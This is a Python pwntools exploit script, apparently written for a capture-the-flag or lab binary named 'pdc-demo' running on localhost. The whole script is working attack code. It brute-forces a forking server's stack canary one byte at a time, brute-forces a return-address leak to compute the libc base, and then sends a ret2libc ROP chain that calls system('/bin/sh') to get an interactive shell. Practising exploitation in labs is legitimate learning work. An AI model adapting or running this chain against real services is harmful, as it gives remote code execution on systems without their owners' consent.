#!/usr/bin/env python3
from pwn import *

context.terminal = ['tmux', 'splitw', '-h']

elf = context.binary = ELF('pdc-demo')
libc = ELF('./libc.so.6')


HOST = 'localhost'
PORT = 1337

def bruteForceCanary():
    CANARY = b"\x00"

    for _ in range(7):          # We already know 1 byte; find the remaining 7 bytes
        for i in range(0x00, 0x100):  # Test values from 0x01 to 0xff
            io = remote(HOST, PORT)
            payload = cyclic(24) + CANARY + bytes([i])
            io.send(payload)
            io.recvuntil(b"### Goodbye!\n")
            # io.recvline()
            response = io.recvall()
            # io.interactive()
            # print(f"res {response}")
            # io.interactive()
            if b"stack smashing detected" in response:
                log.info(f"Byte {hex(i)} killed the canary. Continuing...")
                io.close()
                continue
            else:
                log.success(f"Found canary byte: {hex(i)}")
                CANARY += bytes([i])
                io.close()
                break
        else:
            log.error("Failed to find the next canary byte.")
            break

    log.success(f"Full Canary: 0x{CANARY[::-1].hex()}")
    return u64(CANARY)


def leakingRetAddr():
    LEAK = b"\x90"      # We know the last byte of the elf.win.challenge address as it remains constant

    for _ in range(5):
        for i in range(0x00, 0xff):
            io = remote(HOST, PORT)

            log.info(f"Byte {hex(i)}...")
            payload = cyclic(24) + p64(CANARY) + b"ArcusTen" + LEAK + bytes([i])

            io.send(payload)
            io.recvuntil(b"### Goodbye!\n")
            # io.interactive()

            try:
                response = io.recvline(timeout=1)
                if response:
                    log.success(f"Found leak byte: {hex(i)}")
                    LEAK += bytes([i])
                    io.close()
                    break
            except EOFError:
                log.info(f"Byte {hex(i)} returned EOF. Continuing...")
                io.close()
                continue

    log.success(f"Full LEAK: 0x{LEAK[::-1].hex()}")
    return unpack(LEAK, 'all', endian='little')


def ropChain():
    io = remote(HOST, PORT)
    
    gdb.attach(io, '''
        b *main+799
    ''') if args.GDB else None
    
    # ==========Setting up ROP==============
    rop = ROP(libc)
    POP_RDI = rop.find_gadget(['pop rdi', 'ret'])[0]
    RET = rop.find_gadget(['ret'])[0]
    BIN_SH = next(libc.search(b"/bin/sh"))
    # ======================================

    payload = flat(
        cyclic(24),
        CANARY,
        b"ArcusTen",
        POP_RDI,
        BIN_SH,
        RET,
        libc.sym.system,
    )

    io.send(payload)
    io.interactive()
    

if __name__ == "__main__":

    CANARY = bruteForceCanary()
    input("Canary found. Press Enter to continue...")
    # CANARY = 0x75bd2eceffe82700
    LEAK = leakingRetAddr()
    input("stack value leaked. Press Enter to continue...")
    # LEAK = 0x7ce622430190
    
    log.info("leak:- %#x" % LEAK)
    libc.address = LEAK - 0x22190
    log.info("LIBC BASE:- %#x" % libc.address)
    
    ropChain()
